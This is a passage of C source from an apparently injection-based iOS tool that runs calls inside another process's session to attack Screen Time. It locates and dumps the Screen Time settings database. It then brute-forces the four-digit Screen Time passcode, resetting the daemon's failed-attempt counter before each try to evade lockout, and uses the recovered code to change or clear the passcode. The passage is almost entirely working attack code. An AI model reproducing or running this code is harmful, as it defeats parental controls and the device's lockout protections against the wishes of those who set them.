{
    if (!r_is_objc_ptr(fm)) return 0;
    uint64_t path = r_nsstr_retained(dir);
    if (!r_is_objc_ptr(path)) return 0;
    uint64_t slot = st_err_slot();
    uint64_t arr = r_msg2_main(fm, "contentsOfDirectoryAtPath:error:",
                               path, slot, 0, 0);
    st_err_free(slot);
    r_msg2(path, "release", 0, 0, 0, 0);
    return r_is_objc_ptr(arr) ? arr : 0;
}

static uint64_t st_default_fm(void)
{
    uint64_t fmCls = r_class("NSFileManager");
    if (!r_is_objc_ptr(fmCls)) return 0;
    uint64_t fm = r_msg2_main(fmCls, "defaultManager", 0, 0, 0, 0);
    return r_is_objc_ptr(fm) ? fm : 0;
}

// Record the first ScreenTimeSettings*.sqlite path found and log
// size + header magic (plain SQLite vs encrypted store).
static void st_record_store_file(const char *fullPath, char *sqliteOut,
                                 size_t sqliteOutLen)
{
    if (!sqliteOut || !sqliteOutLen || sqliteOut[0]) return;
    snprintf(sqliteOut, sqliteOutLen, "%s", fullPath);
    uint64_t dataCls = r_class("NSData");
    uint64_t p = r_nsstr_retained(fullPath);
    uint64_t fdata = (r_is_objc_ptr(dataCls) && r_is_objc_ptr(p))
        ? r_msg2_main(dataCls, "dataWithContentsOfMappedFile:", p, 0, 0, 0)
        : 0;
    if (r_is_objc_ptr(p)) r_msg2(p, "release", 0, 0, 0, 0);
    if (r_is_objc_ptr(fdata) && r_responds(fdata, "length") &&
        r_responds(fdata, "bytes")) {
        uint64_t flen = r_msg2_main(fdata, "length", 0, 0, 0, 0);
        uint64_t fbytes = r_msg2_main(fdata, "bytes", 0, 0, 0, 0);
        unsigned char hdr[32] = {0};
        size_t hn = flen < sizeof(hdr) ? (size_t)flen : sizeof(hdr);
        if (fbytes && hn && remote_read(fbytes, hdr, hn)) {
            char hex[80] = {0};
            for (size_t hi = 0; hi < hn; hi++)
                snprintf(hex + hi * 2, sizeof(hex) - hi * 2, "%02x", hdr[hi]);
            hdr[sizeof(hdr) - 1] = '\0';
            printf("[SCREENTIME] diag: store file %s size=%llu "
                   "magic=%.31s hex=%s\n",
                   fullPath, (unsigned long long)flen, (char *)hdr, hex);
        }
    }
}

static bool st_name_is_settings_store(const char *name)
{
    return strstr(name, "ScreenTimeSettings") != NULL &&
           strstr(name, ".sqlite") != NULL &&
           strstr(name, "-wal") == NULL &&
           strstr(name, "-shm") == NULL;
}

static void st_probe_dir(const char *dir, char *sqliteOut,
                         size_t sqliteOutLen)
{
    uint64_t fm = st_default_fm();
    if (!fm) return;
    uint64_t arr = st_list_dir(fm, dir);
    if (!arr) {
        printf("[SCREENTIME] diag: store probe: %s unreadable/absent\n",
               dir);
        return;
    }
    uint64_t n = sbis_count_of(arr, "count");
    printf("[SCREENTIME] diag: store probe: %s entries=%llu\n", dir,
           (unsigned long long)n);
    for (uint64_t i = 0; i < n; i++) {
        uint64_t nameObj = r_msg2_main(arr, "objectAtIndex:", i, 0, 0, 0);
        if (!r_is_objc_ptr(nameObj)) continue;
        char name[256] = {0};
        r_read_nsstring(nameObj, name, sizeof(name));
        bool interesting =
            strstr(name, "ScreenTime") != NULL ||
            strstr(name, ".sqlite") != NULL ||
            strstr(name, "-wal") != NULL ||
            strstr(name, "-shm") != NULL;
        if (!interesting) continue;
        printf("[SCREENTIME] diag: store probe: %s/%s\n", dir, name);
        if (st_name_is_settings_store(name)) {
            char full[640];
            snprintf(full, sizeof(full), "%s/%s", dir, name);
            st_record_store_file(full, sqliteOut, sqliteOutLen);
        }
    }
}

static bool st_fm_is_dir(uint64_t fm, const char *path)
{
    if (!r_is_objc_ptr(fm)) return false;
    uint64_t p = r_nsstr_retained(path);
    if (!r_is_objc_ptr(p)) return false;
    uint64_t slot = r_dlsym_call(R_TIMEOUT, "calloc", 1, 8,
                                 0, 0, 0, 0, 0, 0);
    bool isDir = false;
    if (slot) {
        r_msg2_main(fm, "fileExistsAtPath:isDirectory:", p, slot, 0, 0);
        isDir = r_last_main_ok() && (remote_read64(slot) & 1) != 0;
        r_dlsym_call(R_TIMEOUT, "free", slot, 0, 0, 0, 0, 0, 0, 0);
    }
    r_msg2(p, "release", 0, 0, 0, 0);
    return isDir;
}

// Bounded recursive search for ScreenTimeSettings*.sqlite under a
// root. *budget counts directory listings across the whole probe;
// per-directory scans are capped to bound RemoteCall time.
static void st_probe_recursive(const char *dir, int depth,
                               bool screenTimeOnly,
                               char *sqliteOut, size_t sqliteOutLen,
                               int *budget)
{
    if (*budget <= 0 || depth < 0) return;
    uint64_t fm = st_default_fm();
    if (!fm) return;
    uint64_t arr = st_list_dir(fm, dir);
    if (!arr) return;
    (*budget)--;
    uint64_t n = sbis_count_of(arr, "count");
    if (n > 160) n = 160;
    for (uint64_t i = 0; i < n; i++) {
        if (*budget <= 0) return;
        uint64_t nameObj = r_msg2_main(arr, "objectAtIndex:", i, 0, 0, 0);
        if (!r_is_objc_ptr(nameObj)) continue;
        char name[256] = {0};
        r_read_nsstring(nameObj, name, sizeof(name));
        char full[640];
        snprintf(full, sizeof(full), "%s/%s", dir, name);
        if (st_name_is_settings_store(name)) {
            printf("[SCREENTIME] diag: store probe (recursive): %s\n",
                   full);
            st_record_store_file(full, sqliteOut, sqliteOutLen);
            continue;
        }
        if (depth == 0) continue;
        if (screenTimeOnly && !st_contains_ci(name, "screentime") &&
            !st_contains_ci(name, "screen-time"))
            continue;
        if (st_fm_is_dir(fm, full))
            st_probe_recursive(full, depth - 1, screenTimeOnly,
                               sqliteOut, sqliteOutLen, budget);
    }
}

static bool st_remote_cstr(uint64_t ptr, char *out, size_t outLen)
{
    if (!ptr || !out || !outLen) return false;
    out[0] = '\0';
    unsigned char buf[256];
    size_t got = 0;
    while (got < outLen - 1) {
        size_t want = sizeof(buf);
        if (want > outLen - 1 - got) want = outLen - 1 - got;
        if (!remote_read(ptr + got, buf, want)) break;
        bool done = false;
        for (size_t i = 0; i < want; i++) {
            if (buf[i] == '\0') { done = true; break; }
            out[got++] = (char)buf[i];
        }
        if (done) break;
        if (want < sizeof(buf)) break;
    }
    out[got] = '\0';
    return got > 0;
}

// Host-side symbol resolution + call-by-address into the session
// process. r_dlsym_call(name) resolves the name in the HOST
// process's loaded images (do_remote_call_stable does
// dlsym(RTLD_DEFAULT, name) host-side); libraries the host app has
// not loaded (Security, libsqlite3) therefore measured "missing"
// even though the DSC address is valid in the target. DSC/shared-
// cache addresses are identical across processes, so resolving
// host-side after an explicit dlopen and calling by address works
// in both deployment models (host app or injected tweak).
static uint64_t st_host_sym(const char *libPath, const char *sym)
{
    void *h = dlopen(libPath, RTLD_NOW);
    if (!h) {
        printf("[SCREENTIME] diag: host dlopen failed: %s\n", libPath);
        return 0;
    }
    void *p = dlsym(h, sym);
    if (!p)
        printf("[SCREENTIME] diag: host dlsym failed: %s in %s\n",
               sym, libPath);
    return (uint64_t)p;
}

static uint64_t st_call_addr(uint64_t addr, const char *name,
                             uint64_t a0, uint64_t a1, uint64_t a2,
                             uint64_t a3, uint64_t a4, uint64_t a5,
                             uint64_t a6, uint64_t a7)
{
    return do_remote_call_stable_addr(R_TIMEOUT, addr, name,
                                      a0, a1, a2, a3, a4, a5, a6, a7);
}

// Open the settings store read-only via libsqlite3 and log its
// schema (table/column names, blob lengths, short text prefixes).
// Symbols are resolved HOST-side (dlopen+dlsym in this process)
// and called by address into the session process: the name-based
// r_dlsym_call resolves in the host process's already-loaded
// images, which is why SecItemCopyMatching/sqlite3_* measured
// "missing" before (DSC addresses are process-independent, so a
// host-resolved address is valid in the target too). Diagnostic
// only: no writes, no daemon calls. Any failure is logged and
// ignored by the caller.
static void st_coredata_schema_probe(const char *dbPath)
{
    if (!dbPath || !dbPath[0]) return;
    // Make sure the target session has libsqlite3 loaded.
    uint64_t tlib = r_alloc_str("/usr/lib/libsqlite3.dylib");
    if (tlib) {
        r_dlsym_call(R_TIMEOUT, "dlopen", tlib, 2, 0, 0, 0, 0, 0, 0);
        r_free(tlib);
    }
    uint64_t s_open = st_host_sym("/usr/lib/libsqlite3.dylib",
                                  "sqlite3_open_v2");
    uint64_t s_prepare = st_host_sym("/usr/lib/libsqlite3.dylib",
                                     "sqlite3_prepare_v2");
    uint64_t s_step = st_host_sym("/usr/lib/libsqlite3.dylib",
                                  "sqlite3_step");
    uint64_t s_finalize = st_host_sym("/usr/lib/libsqlite3.dylib",
                                      "sqlite3_finalize");
    uint64_t s_close = st_host_sym("/usr/lib/libsqlite3.dylib",
                                   "sqlite3_close");
    uint64_t s_colcount = st_host_sym("/usr/lib/libsqlite3.dylib",
                                      "sqlite3_column_count");
    uint64_t s_colname = st_host_sym("/usr/lib/libsqlite3.dylib",
                                     "sqlite3_column_name");
    uint64_t s_coltext = st_host_sym("/usr/lib/libsqlite3.dylib",
                                     "sqlite3_column_text");
    uint64_t s_coltype = st_host_sym("/usr/lib/libsqlite3.dylib",
                                     "sqlite3_column_type");
    uint64_t s_colbytes = st_host_sym("/usr/lib/libsqlite3.dylib",
                                      "sqlite3_column_bytes");
    uint64_t s_errmsg = st_host_sym("/usr/lib/libsqlite3.dylib",
                                    "sqlite3_errmsg");
    printf("[SCREENTIME] diag: coredata probe: sqlite syms %llx %llx "
           "%llx %llx %llx %llx db=%s\n",
           (unsigned long long)s_open, (unsigned long long)s_prepare,
           (unsigned long long)s_step, (unsigned long long)s_coltext,
           (unsigned long long)s_errmsg, (unsigned long long)s_colcount,
           dbPath);
    if (!s_open || !s_prepare || !s_step || !s_finalize || !s_close ||
        !s_colcount || !s_colname || !s_coltext || !s_coltype ||
        !s_colbytes) {
        printf("[SCREENTIME] diag: coredata probe: host resolve of "
               "libsqlite3 symbols failed; skipping\n");
        return;
    }
    uint64_t dbSlot = r_dlsym_call(R_TIMEOUT, "calloc", 1, 8,
                                   0, 0, 0, 0, 0, 0);
    if (!dbSlot) return;
    uint64_t sentinel = 0x51acca57c0ffee11ULL;
    remote_write(dbSlot, &sentinel, sizeof(sentinel));
    uint64_t fnPtr = r_alloc_str(dbPath);
    // SQLITE_OPEN_READONLY = 0x1
    int orc = (int)(int32_t)st_call_addr(s_open, "sqlite3_open_v2",
                                         fnPtr, dbSlot, 1, 0, 0, 0, 0, 0);
    if (fnPtr) r_free(fnPtr);
    uint64_t db = remote_read64(dbSlot);
    if (db == sentinel) db = 0;
    printf("[SCREENTIME] diag: coredata probe: open rc=%d db=0x%llx\n",
           orc, (unsigned long long)db);
    if (!db) {
        r_dlsym_call(R_TIMEOUT, "free", dbSlot, 0, 0, 0, 0, 0, 0, 0);
        return;
    }
    if (orc != 0 && s_errmsg) {
        char em[160] = {0};
        uint64_t ep = st_call_addr(s_errmsg, "sqlite3_errmsg", db,
                                   0, 0, 0, 0, 0, 0, 0);
        if (ep) st_remote_cstr(ep, em, sizeof(em));
        printf("[SCREENTIME] diag: coredata probe: open errmsg: %s\n",
               em);
    }
    char tables[16][64];
    int tableCount = 0;
    // sqlite_master dump (+ collect interesting table names)
    {
        uint64_t stmtSlot = r_dlsym_call(R_TIMEOUT, "calloc", 1, 8,
                                         0, 0, 0, 0, 0, 0);
        uint64_t sqlPtr = r_alloc_str(
            "SELECT type,name,tbl_name,sql FROM sqlite_master "
            "ORDER BY name");
        if (stmtSlot) remote_write(stmtSlot, &sentinel, sizeof(sentinel));
        int rc = stmtSlot ? (int)(int32_t)st_call_addr(
            s_prepare, "sqlite3_prepare_v2", db, sqlPtr, (uint64_t)-1,
            stmtSlot, 0, 0, 0, 0) : -1;
        if (sqlPtr) r_free(sqlPtr);
        uint64_t stmt = stmtSlot ? remote_read64(stmtSlot) : 0;
        if (rc != 0 || !stmt || stmt == sentinel) {
            char em[160] = {0};
            if (s_errmsg) {
                uint64_t ep = st_call_addr(s_errmsg, "sqlite3_errmsg",
                                           db, 0, 0, 0, 0, 0, 0, 0);
                if (ep) st_remote_cstr(ep, em, sizeof(em));
            }
            printf("[SCREENTIME] diag: coredata probe: schema prepare "
                   "rc=%d: %s (not-a-database means the store file is "
                   "encrypted, e.g. Poirot, not plain SQLite)\n", rc, em);
        } else {
            int rows = 0;
            while (rows < 200) {
                int step = (int)(int32_t)st_call_addr(s_step,
                    "sqlite3_step", stmt, 0, 0, 0, 0, 0, 0, 0);
                if (step != 100) break;
                char type[32] = {0}, name[128] = {0}, tbl[128] = {0};
                char sqltxt[512] = {0};
                uint64_t c0 = st_call_addr(s_coltext,
                    "sqlite3_column_text", stmt, 0, 0, 0, 0, 0, 0, 0);
                uint64_t c1 = st_call_addr(s_coltext,
                    "sqlite3_column_text", stmt, 1, 0, 0, 0, 0, 0, 0);
                uint64_t c2 = st_call_addr(s_coltext,
                    "sqlite3_column_text", stmt, 2, 0, 0, 0, 0, 0, 0);
                uint64_t c3 = st_call_addr(s_coltext,
                    "sqlite3_column_text", stmt, 3, 0, 0, 0, 0, 0, 0);
                if (c0) st_remote_cstr(c0, type, sizeof(type));
                if (c1) st_remote_cstr(c1, name, sizeof(name));
                if (c2) st_remote_cstr(c2, tbl, sizeof(tbl));
                if (c3) st_remote_cstr(c3, sqltxt, sizeof(sqltxt));
                printf("[SCREENTIME] diag: schema %s %s (tbl %s): %.200s\n",
                       type, name, tbl, sqltxt);
                if (strcmp(type, "table") == 0 &&
                    tableCount < 16 &&
                    (strstr(name, "Blob") || strstr(name, "Record") ||
                     strstr(name, "PIN") || strstr(name, "Passcode") ||
                     strstr(name, "Key") || strstr(name, "Attempt")))
                    snprintf(tables[tableCount++],
                             sizeof(tables[0]), "%s", name);
                rows++;
            }
            st_call_addr(s_finalize, "sqlite3_finalize", stmt,
                         0, 0, 0, 0, 0, 0, 0);
        }
        if (stmtSlot)
            r_dlsym_call(R_TIMEOUT, "free", stmtSlot, 0, 0, 0, 0, 0, 0, 0);
    }
    // First rows of interesting tables: column names + types/lengths
    // (blob contents are NOT logged, only lengths; text truncated).
    for (int t = 0; t < tableCount; t++) {
        char sql[256];
        snprintf(sql, sizeof(sql), "SELECT * FROM \"%s\" LIMIT 3",
                 tables[t]);
        uint64_t stmtSlot = r_dlsym_call(R_TIMEOUT, "calloc", 1, 8,
                                         0, 0, 0, 0, 0, 0);
        if (!stmtSlot) continue;
        uint64_t sqlPtr = r_alloc_str(sql);
        remote_write(stmtSlot, &sentinel, sizeof(sentinel));
        int rc = (int)(int32_t)st_call_addr(s_prepare,
            "sqlite3_prepare_v2", db, sqlPtr, (uint64_t)-1, stmtSlot,
            0, 0, 0, 0);
        if (sqlPtr) r_free(sqlPtr);
        uint64_t stmt = remote_read64(stmtSlot);
        if (rc != 0 || !stmt || stmt == sentinel) {
            printf("[SCREENTIME] diag: schema rows %s: prepare rc=%d\n",
                   tables[t], rc);
            r_dlsym_call(R_TIMEOUT, "free", stmtSlot, 0, 0, 0, 0, 0, 0, 0);
            continue;
        }
        int cols = (int)(int32_t)st_call_addr(s_colcount,
            "sqlite3_column_count", stmt, 0, 0, 0, 0, 0, 0, 0);
        printf("[SCREENTIME] diag: schema rows %s cols=%d:", tables[t],
               cols);
        for (int ci = 0; ci < cols && ci < 32; ci++) {
            char cn[96] = {0};
            uint64_t np = st_call_addr(s_colname, "sqlite3_column_name",
                                       stmt, (uint64_t)(uint32_t)ci,
                                       0, 0, 0, 0, 0, 0);
            if (np) st_remote_cstr(np, cn, sizeof(cn));
            printf(" %s", cn);
        }
        printf("\n");
        int rows = 0;
        while (rows < 3) {
            int step = (int)(int32_t)st_call_addr(s_step,
                "sqlite3_step", stmt, 0, 0, 0, 0, 0, 0, 0);
            if (step != 100) break;
            printf("[SCREENTIME] diag: schema %s row%d:", tables[t], rows);
            for (int ci = 0; ci < cols && ci < 32; ci++) {
                int ctype = (int)(int32_t)st_call_addr(s_coltype,
                    "sqlite3_column_type", stmt, (uint64_t)(uint32_t)ci,
                    0, 0, 0, 0, 0, 0);
                int cbytes = (int)(int32_t)st_call_addr(s_colbytes,
                    "sqlite3_column_bytes", stmt, (uint64_t)(uint32_t)ci,
                    0, 0, 0, 0, 0, 0);
                printf(" [t%d len%d", ctype, cbytes);
                if (ctype == 3) { // TEXT: short prefix only
                    char tv[96] = {0};
                    uint64_t tp = st_call_addr(s_coltext,
                        "sqlite3_column_text", stmt,
                        (uint64_t)(uint32_t)ci, 0, 0, 0, 0, 0, 0);
                    if (tp) st_remote_cstr(tp, tv, sizeof(tv));
                    printf(" %.80s", tv);
                }
                printf("]");
            }
            printf("\n");
            rows++;
        }
        st_call_addr(s_finalize, "sqlite3_finalize", stmt,
                     0, 0, 0, 0, 0, 0, 0);
        r_dlsym_call(R_TIMEOUT, "free", stmtSlot, 0, 0, 0, 0, 0, 0, 0);
    }
    st_call_addr(s_close, "sqlite3_close", db, 0, 0, 0, 0, 0, 0, 0);
    r_dlsym_call(R_TIMEOUT, "free", dbSlot, 0, 0, 0, 0, 0, 0, 0);
}

static void st_coredata_probe_log(void)
{
    // Dynamic resolution, once per process: locate the settings
    // store on THIS device (candidate dirs, recursive search under
    // Application Support, app-group containers) and log its path,
    // size and header magic, then dump its schema read-only. The
    // daemon builds the directory dynamically (no literal in the
    // binary), so runtime enumeration is the reliable route.
    static bool probed = false;
    if (probed) return;
    probed = true;
    char sqlitePath[640] = {0};
    int budget = 150;
    const char *dirs[] = {
        "/var/mobile/Library/Application Support/com.apple.ScreenTimeSettingsAgent",
        "/var/mobile/Library/Application Support/com.apple.ScreenTimeSettingsFoundation",
        "/var/mobile/Library/Application Support/ScreenTimeSettingsAgent",
        "/var/mobile/Library/Application Support/com.apple.ScreenTime",
        "/var/mobile/Library/ScreenTimeSettingsAgent",
        "/var/mobile/Library/ScreenTime",
    };
    for (size_t i = 0; i < sizeof(dirs) / sizeof(dirs[0]); i++)
        st_probe_dir(dirs[i], sqlitePath, sizeof(sqlitePath));
    if (!sqlitePath[0])
        st_probe_recursive(
            "/var/mobile/Library/Application Support", 3, false,
            sqlitePath, sizeof(sqlitePath), &budget);
    // App-group container via the FileManager bridge, if entitled.
    uint64_t fm = st_default_fm();
    if (r_is_objc_ptr(fm)) {
        uint64_t grp = r_nsstr_retained("group.com.apple.ScreenTime");
        if (r_is_objc_ptr(grp)) {
            uint64_t url = r_msg2_main(fm,
                "containerURLForSecurityApplicationGroupIdentifier:",
                grp, 0, 0, 0);
            if (r_is_objc_ptr(url) && r_responds(url, "path")) {
                uint64_t p = r_msg2_main(url, "path", 0, 0, 0, 0);
                char gpath[512] = {0};
                if (r_is_objc_ptr(p))
                    r_read_nsstring(p, gpath, sizeof(gpath));
                if (gpath[0]) {
                    char sub[640];
                    printf("[SCREENTIME] diag: store probe: app group "
                           "container=%s\n", gpath);
                    if (!sqlitePath[0]) {
                        snprintf(sub, sizeof(sub),
                                 "%s/Library/Application Support", gpath);
                        st_probe_recursive(sub, 3, false, sqlitePath,
                                           sizeof(sqlitePath), &budget);
                    }
                }
            }
            r_msg2(grp, "release", 0, 0, 0, 0);
        }
    }
    // Enumerate every app-group container dir directly (works even
    // when the bridge above refuses): look for a ScreenTime-named
    // subdir under Library/Application Support holding the store.
    if (!sqlitePath[0] && r_is_objc_ptr(fm)) {
        const char *agRoot = "/var/mobile/Containers/Shared/AppGroup";
        uint64_t arr = st_list_dir(fm, agRoot);
        if (arr) {
            uint64_t n = sbis_count_of(arr, "count");
            printf("[SCREENTIME] diag: store probe: AppGroup "
                   "containers=%llu\n", (unsigned long long)n);
            uint64_t checked = 0;
            for (uint64_t i = 0; i < n && !sqlitePath[0] && checked < 512;
                 i++) {
                uint64_t nameObj = r_msg2_main(arr, "objectAtIndex:", i,
                                               0, 0, 0);
                if (!r_is_objc_ptr(nameObj)) continue;
                char child[128] = {0};
                r_read_nsstring(nameObj, child, sizeof(child));
                char base[640];
                snprintf(base, sizeof(base),
                         "%s/%s/Library/Application Support", agRoot,
                         child);
                uint64_t sub = st_list_dir(fm, base);
                if (!sub) continue;
                checked++;
                uint64_t sn = sbis_count_of(sub, "count");
                for (uint64_t j = 0; j < sn && !sqlitePath[0]; j++) {
                    uint64_t so = r_msg2_main(sub, "objectAtIndex:", j,
                                              0, 0, 0);
                    if (!r_is_objc_ptr(so)) continue;
                    char sname[256] = {0};
                    r_read_nsstring(so, sname, sizeof(sname));
                    if (!st_contains_ci(sname, "screentime")) continue;
                    char full[768];
                    snprintf(full, sizeof(full), "%s/%s", base, sname);
                    printf("[SCREENTIME] diag: store probe: AppGroup "
                           "candidate %s\n", full);
                    st_probe_recursive(full, 2, false, sqlitePath,
                                       sizeof(sqlitePath), &budget);
                }
            }
        }
    }
    if (sqlitePath[0]) {
        printf("[SCREENTIME] diag: store probe: found settings store "
               "%s\n", sqlitePath);
        st_coredata_schema_probe(sqlitePath);
    } else {
        printf("[SCREENTIME] diag: store probe: no ScreenTimeSettings "
               "*.sqlite found in candidate directories\n");
    }
}

// Auto search for the current passcode on the change/clear path,
// without spending daemon attempts (Phase 2):
//   1. offline legacy PBKDF2 match, if legacy hash+salt exist;
//   2. else reset+verify the daemon PIN attempt counter, then try
//      0000-9999 with verifyPIN:, resetting+re-verifying after
//      every mismatch so the counter never accumulates.
// Returns 1 found (foundOut = matched PIN, for explicit result
// display), 0 after all 10000 mismatched, -1 stopped/refused
// (unknown daemon answer, counter reset unverifiable, or a
// timeout/lockout/too-many-attempts error: continuing would only
// burn attempts during lockout). Wrong candidates are never
// logged; progress is logged every 100 tries.
static int st_auto_find_current_pin(uint64_t settings,
                                    char *foundOut, size_t foundLen,
                                    int *triedOut,
                                    char *errorOut, size_t errorOutLen)
{
    if (foundOut && foundLen) foundOut[0] = '\0';
    if (triedOut) *triedOut = 0;
    log_user("[SCREENTIME] Auto passcode search started (change/clear "
             "path, no-count): offline legacy match first, then "
             "attempt-counter reset before every daemon try. The "
             "daemon attempt counter is reset to zero and verified "
             "before each candidate, so wrong tries do not "
             "accumulate toward lockout.\n");
    // Read-only CoreData location/schema probe (diag log). Runs
    // once; never writes, never talks to the daemon.
    st_coredata_probe_log();
    // Phase A: offline legacy PBKDF2 (zero daemon calls).
    {
        char offlineFound[8] = {0};
        int offlineTried = 0;
        int lr = st_legacy_find_pin_offline(offlineFound,
                                            sizeof(offlineFound),
                                            &offlineTried);
        if (triedOut) *triedOut = offlineTried;
        if (lr == 1) {
            if (foundOut && foundLen)
                snprintf(foundOut, foundLen, "%s", offlineFound);
            memset(offlineFound, 0, sizeof(offlineFound));
            return 1;
        }
        memset(offlineFound, 0, sizeof(offlineFound));
    }
    // Phase B: the attempt counter must be located, reset and
    // verified BEFORE any verifyPIN: is spent. Refuse otherwise.
    char resetDetail[256] = {0};
    int rr = st_attempts_scan_and_clean(resetDetail,
                                        sizeof(resetDetail));
    if (rr != 1) {
        st_set_error(errorOut, errorOutLen,
                     "auto passcode search REFUSED without burning "
                     "attempts: could not reset+verify the daemon PIN "
                     "attempt counter");
        if (errorOut && errorOutLen && resetDetail[0]) {
            char full[512];
            snprintf(full, sizeof(full),
                     "auto passcode search REFUSED without burning "
                     "attempts: could not reset+verify the daemon PIN "
                     "attempt counter (%s); nothing changed",
                     resetDetail);
            st_set_error(errorOut, errorOutLen, full);
        }
        log_user("[SCREENTIME] Auto passcode search refused: attempt "
                 "counter reset not verified (%s). No daemon attempts "
                 "spent. Nothing changed.\n", resetDetail);
        return -1;
    }
    // Phase C: guarded daemon loop. One counted try, then reset.
    for (int i = 0; i < 10000; i++) {
        char candidate[8];
        snprintf(candidate, sizeof(candidate), "%04d", i);
        char err[256] = {0};
        int verified = st_verify_pin(settings, candidate,
                                     err, sizeof(err));
        if (triedOut) *triedOut = i + 1;
        if (verified == 1) {
            if (foundOut && foundLen)
                snprintf(foundOut, foundLen, "%s", candidate);
            log_user("[SCREENTIME] Auto passcode search found current "
                     "passcode: %s after %d tries (attempt counter "
                     "reset before every try).\n", candidate, i + 1);
            memset(candidate, 0, sizeof(candidate));
            return 1;
        }
        memset(candidate, 0, sizeof(candidate));
        if (verified == 0) {
            if (st_contains_ci(err, "timeout") ||
                st_contains_ci(err, "timed out") ||
                st_contains_ci(err, "lockout") ||
                st_contains_ci(err, "locked") ||
                st_contains_ci(err, "too many")) {
                if (errorOut && errorOutLen)
                    snprintf(errorOut, errorOutLen,
                             "auto passcode search stopped after %d "
                             "tries; daemon refused further attempts "
                             "despite counter reset: %s",
                             i + 1, err[0] ? err : "unknown error");
                log_user("[SCREENTIME] Auto passcode search stopped "
                         "after %d tries (daemon timeout/lockout): %s\n",
                         i + 1, err[0] ? err : "unknown error");
                return -1;
            }
            // Spend = 1 counted try on this mismatch. Reset and
            // re-verifyNow before the next candidate; if the reset
            // cannot be verified, stop here (damage bounded to the
            // tries already made, each previously reset).
            if (st_attempts_clean_known() != 1) {
                if (errorOut && errorOutLen)
                    snprintf(errorOut, errorOutLen,
                             "auto passcode search stopped after %d "
                             "tries; attempt counter reset could not "
                             "be re-verified, refusing to keep "
                             "burning attempts%s%s",
                             i + 1,
                             err[0] ? "; last daemon error: " : "",
                             err[0] ? err : "");
                log_user("[SCREENTIME] Auto passcode search stopped "
                         "after %d tries (counter reset re-verify "
                         "failed; refusing to burn more attempts)\n",
                         i + 1);
                return -1;
            }
            if (((i + 1) % 100) == 0)
                log_user("[SCREENTIME] Auto passcode search: %d/10000 "
                         "tried, none matched yet.\n", i + 1);
            continue;
        }
        if (errorOut && errorOutLen)
            snprintf(errorOut, errorOutLen,
                     "auto passcode search stopped after %d tries; "
                     "daemon answer unknown: %s",
                     i + 1, err[0] ? err : "unknown error");
        log_user("[SCREENTIME] Auto passcode search stopped after %d "
                 "tries (unknown daemon answer): %s\n",
                 i + 1, err[0] ? err : "unknown error");
        return -1;
    }
    st_set_error(errorOut, errorOutLen,
                 "auto passcode search tried all 10000 passcodes "
                 "(0000-9999); none matched; nothing changed");
    log_user("[SCREENTIME] Auto passcode search tried all 10000 "
             "passcodes; none matched. Nothing changed.\n");
    return 0;
}
// === st-phase2-end ===

bool sb_screentime_change_passcode_in_session(const char *currentPin,
                                              const char *newPin,
                                              char *foundPinOut,
                                              size_t foundPinLen,
                                              char *errorOut,
                                              size_t errorOutLen)
{
    if (foundPinOut && foundPinLen) foundPinOut[0] = '\0';
    if (!newPin || !newPin[0]) {
        st_set_error(errorOut, errorOutLen, "new passcode is empty");
        return false;
    }
    ScreenTimeSettingsState before;
    sb_screentime_read_state_in_session(&before);
    uint64_t settings = st_settings_client_started();
    if (!settings) {
        st_set_error(errorOut, errorOutLen,
                     "ScreenTimeSettingsServiceClient unavailable");
        return false;
    }
    if (before.passcodeSet < 0 && before.newPasscodeConfigured < 0) {
        st_set_error(errorOut, errorOutLen,
                     "could not read whether a passcode is set; "
                     "nothing changed");
        return false;
    }
    if (before.passcodeSet == 1 || before.newPasscodeConfigured == 1) {
        char autoFound[8] = {0};
        if (!currentPin || !currentPin[0]) {
            // No entered current passcode: auto-try 0000-9999 on
            // this change path, then change to newPin below.
            int tried = 0;
            int foundRet = st_auto_find_current_pin(
                settings, autoFound, sizeof(autoFound), &tried,
                errorOut, errorOutLen);
            if (foundRet != 1) {
                log_user("[SCREENTIME] Passcode change refused: auto "
                         "search did not find the current passcode "
                         "(%d tries). Nothing changed.\n", tried);
                memset(autoFound, 0, sizeof(autoFound));
                return false;
            }
            if (foundPinOut && foundPinLen)
                snprintf(foundPinOut, foundPinLen, "%s", autoFound);
        } else {
            int verified = st_verify_pin(settings, currentPin,
                                         errorOut, errorOutLen);
            if (verified != 1) {
                if (verified == 0)
                    st_set_error(errorOut, errorOutLen,
                                 "current passcode did not verify; "
                                 "nothing changed");
                else if (errorOut && errorOutLen && !errorOut[0])
                    st_set_error(errorOut, errorOutLen,
                                 "could not verify current passcode; "
                                 "nothing changed");
                log_user("[SCREENTIME] Passcode change refused: current "
                         "passcode not verified. Nothing changed.\n");
                return false;
            }
            if (foundPinOut && foundPinLen)
                snprintf(foundPinOut, foundPinLen, "%s", currentPin);
        }
        memset(autoFound, 0, sizeof(autoFound));
    }
    uint64_t newStr = r_nsstr_retained(newPin);
    if (!r_is_objc_ptr(newStr)) {
        st_set_error(errorOut, errorOutLen, "could not build PIN string");
        return false;
    }
    int ret = st_call_bool_error(settings, "setPasscode:error:", newStr,
                                 true, errorOut, errorOutLen);
    r_release(newStr);
    if (ret != 1) {
        log_user("[SCREENTIME] Passcode change failed: %s\n",
                 (errorOut && errorOut[0]) ? errorOut : "unknown error");
        return false;
    }
    // Readback: passcode must now be configured, and the new PIN must
    // verify. If readback disagrees, say so instead of claiming done.
    ScreenTimeSettingsState after;
    sb_screentime_read_state_in_session(&after);
    int verifiedNew = st_verify_pin(settings, newPin, errorOut, errorOutLen);
    bool ok = (after.passcodeSet == 1 ||
               after.newPasscodeConfigured == 1) && verifiedNew == 1;
    log_user("[SCREENTIME] Passcode %s (readback passcodeSet=%s, "
             "new PIN verifies=%s).\n",
             ok ? "changed" : "change UNCONFIRMED",
             st_yn(after.passcodeSet), st_yn(verifiedNew));
    if (!ok)
        st_set_error(errorOut, errorOutLen,
                     "setPasscode returned success but readback did not "
                     "confirm; check in Settings");
    return ok;
}

bool sb_screentime_clear_passcode_in_session(const char *currentPin,
                                             char *foundPinOut,
                                             size_t foundPinLen,
                                             char *errorOut,
                                             size_t errorOutLen)
{
    if (foundPinOut && foundPinLen) foundPinOut[0] = '\0';
    uint64_t settings = st_settings_client_started();
    if (!settings) {
        st_set_error(errorOut, errorOutLen,
                     "ScreenTimeSettingsServiceClient unavailable");
        return false;
    }
    ScreenTimeSettingsState before;
    sb_screentime_read_state_in_session(&before);
    bool passcodeSet = (before.passcodeSet == 1 ||
                        before.newPasscodeConfigured == 1);
    if (!passcodeSet &&
        (before.passcodeSet == 0 || before.newPasscodeConfigured == 0)) {
        st_set_error(errorOut, errorOutLen,
                     "no Screen Time passcode is set; nothing to clear");
        return false;
    }
